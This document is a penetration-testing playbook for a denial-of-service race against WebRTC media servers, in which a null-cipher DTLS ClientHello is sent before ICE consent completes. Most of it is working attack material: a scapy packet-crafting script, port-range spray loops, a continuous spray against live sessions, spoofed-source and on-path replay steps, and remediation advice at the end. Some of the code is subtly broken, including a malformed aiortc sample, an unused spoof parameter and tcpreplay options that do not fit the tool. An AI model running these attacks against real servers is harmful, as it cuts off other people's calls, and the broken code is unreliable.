# WebRTC Media-Server DTLS/ICE Race DoS — Field Playbook

## Scope and target model

A WebRTC media server (SFU/MCU, or an SFU-embedded component) allocates an **ephemeral UDP port per media session** after signaling, uses **ICE/STUN** to validate the peer address, then runs **DTLS** to derive SRTP keys. The DoS is a race: a DTLS `ClientHello` that arrives **before** ICE consent completes is processed instead of (or ahead of) the legitimate peer's handshake, and advertising a null cipher suite (`0x0000`, `TLS_NULL_WITH_NULL_NULL`) makes the server abort the handshake so the SRTP session never starts.

Result: media session permanently dead for that participant; repeated attempts degrade service availability without any authentication.

## Preconditions and test authorization

| Item | Requirement | Notes |
|---|---|---|
| Scope | Explicit written authorization for the media server IP and UDP port range | UDP-only DoS; no auth bypass required |
| Network position | UDP packets must reach the media server's media port range (same L3 path as media traffic) | Hairpin/NAT loops may break source validation |
| Local tooling | `scapy`, `nmap`, `tcpdump`, `openssl`, `coturn` utils (`stunclient`, `turnutils_uclient`) | `pipx install scapy` / `apt install nmap tcpdump coturn` |
| Privileges | Root or `CAP_NET_RAW` for sniffing and raw injection | Plain UDP `sendto` needs none; spoofed-source tests need raw |
| Victim simulator | Chromium-based build with `JsepTransport::AddRemoteCandidates` patched to delay remote candidates, or an `aiortc` peer | Needed to make the server's own ICE validation succeed while you win the race |
| Observability | Server DTLS/ICE logs, or host packet capture on the media interface | Success = handshake error, no SRTP |

Non-vulnerable by construction — do not waste time:
- Browser/agent acts as the **DTLS server** (DTLS role inversion) and the media server is the DTLS client.
- Media server uses **fixed / non-ephemeral** ports for media sessions.
- Target is a **TURN relay only** (no media server, no DTLS-SRTP termination).

## Phase 1 — Discover the media plane

### 1.1 Identify the signaling channel and the media server

**When to use:** always, first step; everything else depends on knowing where ICE candidates come from.

1. Collect a real session's signaling traffic. Options, in order of preference:
   - Browser DevTools → Network → filter `Offer`/`Answer`/`candidate`.
   - `tcpdump -i any -n -s0 -w signaling.pcap 'tcp port 443 or tcp port 8080'`
   - `mitmproxy --mode reverse --listen-port 8080 https://<app-host>` (if the app allows a proxy CA).
2. In the SDP, record: `ufrag`, `pwd`, `ice-lite` presence, `setup` role (`actpass` = server may be DTLS server or client), and every `a=candidate:` line including the **port** and **type** (`host`, `srflx`, `relay`).
3. Classify the candidate types:
   - `host` candidate on the media server's **ephemeral** UDP port → server terminates DTLS → this playbook applies.
   - only `relay` candidates → TURN only → the DTLS race does not apply here; pivot to TURN exposure assessment.
   - `ice-lite` in the SDP → server is ICE-lite and trusts a single nominated pair.
4. Derive the candidate media port range to probe when signaling is unavailable (see 2.1).

### 1.2 Map the UDP media port range

**When to use:** when signaling is unavailable, encrypted, or when you need to widen the race spray.

| Deployment | Typical media UDP range | Probe with |
|---|---|---|
| Linux default ephemeral | `32768-60999` | `nmap -sU -p 32768-60999` |
| Pion / Go media server default | `30000-40000` | `nmap -sU -p 30000-40000` |
| Custom (nginx/mediasoup/Janus config) | read from service config: `grep -r "port_range\|min_port\|max_port\|ice-udp-port-range" /etc/` | targeted `nmap -sU` |

## Phase 2 — Confirm ICE/STUN and DTLS roles

### 2.1 Confirm STUN liveness on candidate ports

**When to use:** to distinguish an ICE-capable media port from random UDP services.

1. Send a STUN Binding Request and check for a Binding Success response:

```bash
stunclient <media-server-ip> <media-port>
```

2. Expected: `Mapped address` equals your source IP/port (or a reflexive address if behind NAT), and the transaction ID is echoed.
3. No response / timeout → port is not doing STUN; either the wrong range or ICE is implemented inside a separate component.
4. Batch probe a range (UDP open scans are slow; use a fast filter script):

```bash
for p in $(seq 30000 30100); do
  timeout 1 stunclient <media-server-ip> $p 2>/dev/null | grep -q "Mapped address" && echo "STUN open: $p";
done
```

### 2.2 Confirm the DTLS role and handshake expectations

**When to use:** before sending anything malicious, so you can distinguish role inversion from a true vulnerable server.

1. Check the SDP `a=setup:` attribute:
   - `a=setup:active` in the **answer** → the media server is the DTLS **client** → not vulnerable to this race (server does not process ClientHello).
   - `a=setup:passive` / `actpass` with server acting as DTLS server → vulnerable candidate.
2. Complete one legitimate handshake with a controlled peer and capture it:

```bash
tcpdump -i any -n -s0 -w dtls-legit.pcap 'udp and (udp[8] = 0x16)'
```

3. In the capture, note the server's `HelloVerifyRequest` cookie behaviour and whether the server sends a `ServerHello` with a cipher suite list.

### 2.3 Confirm the DTLS record filter

**When to use:** to build reliable detection filters and to identify DTLS sessions in noisy captures.

```bash
# DTLS handshake records (content type 22 = 0x16) on any UDP port
tcpdump -i any -n 'udp[8] = 0x16'

# count DTLS handshakes per destination port (session initiation fingerprint)
tcpdump -i any -n -r dtls-legit.pcap 'udp[8] = 0x16' | \
  awk '{print $NF}' | sort | uniq -c | sort -rn | head
```

## Phase 3 — Exploit: win the ICE/DTLS race

### 3.1 Craft a null-cipher DTLS ClientHello

**When to use:** this is the core payload; it forces the server's DTLS stack to reject the handshake.

- Constraints: the record must look like a DTLS 1.x ClientHello with an **empty session id**, **empty cookie**, a 2-byte cipher-suite list containing only `0x0000`, and `0x0100` compression.
- The record header uses content type `22`, legacy version `0xfefd`, epoch `0`, sequence `0`.

```python
#!/usr/bin/env python3
# dtls_null_hello.py — send a DTLS ClientHello advertising TLS_NULL_WITH_NULL_NULL
# usage: dtls_null_hello.py <host> <port> [count] [interval_s] [src_ip]
import os, struct, sys, time, random
from scapy.all import IP, UDP, Raw, send, conf

def dtls_client_hello(cipher_suites=(0x0000,), sess_id=b"", cookie=b""):
    body  = b"\xfe\xfd" + os.urandom(32)      # legacy_version DTLS1.0 + random
    body += bytes([len(sess_id)]) + sess_id     # session id
    body += bytes([len(cookie)]) + cookie       # cookie
    cs = b"".join(struct.pack("!H", c) for c in cipher_suites)
    body += struct.pack("!H", len(cs)) + cs     # cipher suites
    body += b"\x01\x00"                          # compression methods
    body += b"\x00\x00"                          # extensions length = 0
    hs = (b"\x01"                                # handshake type: client_hello
          + struct.pack("!I", len(body))[1:]     # length (3 bytes)
          + b"\x00\x00"                          # message_seq
          + b"\x00\x00\x00"                      # fragment_offset
          + struct.pack("!I", len(body))[1:])    # fragment_length
    payload = hs + body
    rec = (b"\x16"                               # content type: handshake
           + b"\xfe\xfd"                         # legacy version
           + b"\x00\x00"                         # epoch
           + b"\x00" * 6                         # sequence_number
           + struct.pack("!H", len(payload)) + payload)
    return rec

def main():
    host = sys.argv[1]; port = int(sys.argv[2])
    count = int(sys.argv[3]) if len(sys.argv) > 3 else 1
    interval = float(sys.argv[4]) if len(sys.argv) > 4 else 0.05
    conf.verb = 0
    for i in range(count):
        pkt = IP(dst=host, ttl=64) / UDP(sport=random.randint(40000, 60000), dport=port) / Raw(dtls_client_hello())
        send(pkt, verbose=0)
        time.sleep(interval)

if __name__ == "__main__":
    main()
```

Run it:

```bash
# single null-cipher ClientHello to a known media port
python3 dtls_null_hello.py <media-server-ip> <media-port> 1

# rapid spray across the discovered media port range
for p in $(seq 30000 30100); do
  python3 dtls_null_hello.py <media-server-ip> $p 3 0.02 &
done; wait
```

### 3.2 Race the legitimate handshake

**When to use:** to demonstrate denial of service on a live session rather than an isolated probe.

1. Start a continuous low-rate spray on the target media port so the first packet of the victim's session is pre-empted:

```bash
while true; do python3 dtls_null_hello.py <media-server-ip> <media-port> 1 0.05; done
```

2. Trigger the real call from the victim browser (or your instrumented peer). The victim's ICE/STUN consent succeeds, but the server has already failed its DTLS state, so the peer never receives `ServerHello` and media never flows.
3. Increase aggressiveness only as far as needed: the goal is one packet per session attempt, not a volumetric flood. Rate-limit to stay inside the authorized DoS test envelope.

### 3.3 Make the server process your packet before ICE consent (source-validation test)

**When to use:** to prove the server does not drop packets from unverified addresses — the root cause.

1. Send a null-cipher ClientHello **with a spoofed source IP** of the victim's address (server-side LAN or same /24):

```bash
# from a host that can spoof on-path traffic (raw socket, same L2 segment)
python3 dtls_null_hello.py <media-server-ip> <media-port> 1 0 10.0.0.5
```

2. Interpretation:

| Observation | Conclusion |
|---|---|
| Server logs a DTLS error and the real victim's session dies | Vulnerable — server acts on unverified addresses |
| Packet dropped, no server-side log, victim unaffected | Patched — address gating present |

3. On-path (ARP spoof / L2 injection) version:

```bash
# replay a captured DTLS ClientHello from the victim onto the media port
tcpreplay -i eth0 --dstip=<media-server-ip> --dstport=<media-port> dtls-legit.pcap
```

### 3.4 Delay the victim's ICE consent to widen the window (safe simulator)

**When to use:** when the race is too tight to win reliably, or when you must not disturb real users.

1. Instrument the client to withhold remote candidates so ICE consent completes late:
   - Chromium: patch `JsepTransport::AddRemoteCandidates` to sleep (e.g. 5 s) before applying candidates, or to apply them only after the DTLS attempt.
   - Build flag: `--enable-logging=stderr --v=1` to observe the ICE/DTLS state machine.
2. Alternative without a browser: an `aiortc` peer that creates the PC, sets the remote description, and **defers** `addIceCandidate` for N seconds, so the server's ICE validation lags:

```python
import asyncio, time
from aiortc import RTCPeerConnection, RTCSessionDescription

async def main():
    pc = RTCPeerConnection()
    pc.createOffer().then(lambda o: pc.setLocalDescription(o))
    await asyncio.sleep(3)          # let the server allocate its media port
    await pc.setRemoteDescription(await pc.createAnswer())
    # delay candidates -> server ICE consent completes late
    time.sleep(5)
    await pc.close()

asyncio.run(main())
```

3. While the victim peer is stalled, fire the null-cipher ClientHello at the media port advertised in its SDP; then release the victim's candidates and observe that the session is dead.

### 3.5 Spray without signaling (port guessing)

**When to use:** when signaling is inaccessible; treat as lower confidence and keep rates low.

1. Discover candidate UDP ports:

```bash
nmap -sU -p 30000-40000 --min-rate 5000 --max-retries 1 --host-timeout 5m <media-server-ip>
```

2. Send a null-cipher ClientHello to every port that answered STUN, then a low-rate spray to the rest.
3. Verify per-port by checking the server's DTLS log or by observing the victim's session failure — UDP open-ness alone is not proof of exposure.

## Phase 4 — Verification and evidence

### 4.1 Evidence collection

**When to use:** to prove the finding and to rule out your own tooling as the cause.

```bash
# 1. capture during the test
tcpdump -i any -n -s0 -w dtls-race.pcap 'udp and (udp[8] = 0x16)'

# 2. your crafted packets (match the null cipher suite 0000 in the payload)
tshark -r dtls-race.pcap -Y 'udp' -T fields -e frame.time -e ip.src -e ip.dst -e udp.dstport -e udp.length

# 3. server-side view of the handshake failure
journalctl -u <media-server-unit> --since "-10 min" | grep -iE "dtls|handshake|cipher|alert|srtp"
```

### 4.2 Success criteria

| Check | Vulnerable signal | Not vulnerable |
|---|---|---|
| Server log | DTLS handshake error / `no suitable cipher suite` / `alert` after the crafted ClientHello | Packet ignored, no error |
| Victim session | ICE consent OK, DTLS never completes, no `ServerHello`, no SRTP, call drops | Victim call completes normally |
| Session state | Server keeps/creates a session entry that can never become active (resource/FD growth) | Session cleaned up |
| Source validation test (3.3) | Spoofed-source packet processed | Spoofed-source packet dropped |

### 4.3 Distinguish from benign causes

- **Not this bug:** victim browser fails ICE (no STUN response), TURN allocation failure, mDNS `.local` candidate resolution failure, or a symmetric-NAT mismatch — check the browser's `iceconnectionstate` before blaming DTLS.
- **Not this bug:** the server is the DTLS client (`setup:active`) — check the SDP.

## Phase 5 — Adjacent surface

### 5.1 TURN relay exposure

**When to use:** when the deployment also exposes TURN (often the same host/UDP range).

1. Enumerate TURN:

```bash
nmap -sU -p 3478,5349 -sV --script stun-info <host>
stunclient <host> 3478
```

2. Test relay allocation and credential handling:

```bash
turnutils_uclient -u <user> -w <pass> -p 3478 -v <host>
```

3. Check whether relayed candidates can reach internal destinations (RFC 1918 / link-local / cloud metadata) — a relay-to-internal path is a separate, higher-impact finding.

### 5.2 Media-plane resource behaviour

**When to use:** to characterise impact beyond a single session.

```bash
# socket/FD growth on the media server while the spray runs
ss -ulpn | grep -c <media-server-ip>
ls /proc/<pid>/fd | wc -l
```

## Phase 6 — Remediation guidance to relay to the operator

| Control | Effect | Where it lives |
|---|---|---|
| Drop inbound DTLS/media packets from addresses that have not completed ICE consent (gating on validated IP+port pairs) | Root fix | ICE/middleware layer, e.g. `libnice` post-fix releases; ensure the media stack actually consults the validated-pair list |
| Make the server tolerant of a failed pre-consent handshake (no sticky session state, no resource allocation) | Limits DoS impact | Application media server |
| Server-side DTLS role as client, or fixed media ports | Removes the attack class | Deployment configuration |
| Rate-limit and cap DTLS handshakes per source/port | Reduces exploitability | Media server config |
| Alert on repeated DTLS handshake errors and null/empty cipher-suite offers | Detection | Log pipeline / SIEM |

Verification after patching: re-run Phase 3.2 and confirm the victim's call completes and the server no longer logs a handshake error for the crafted packet.
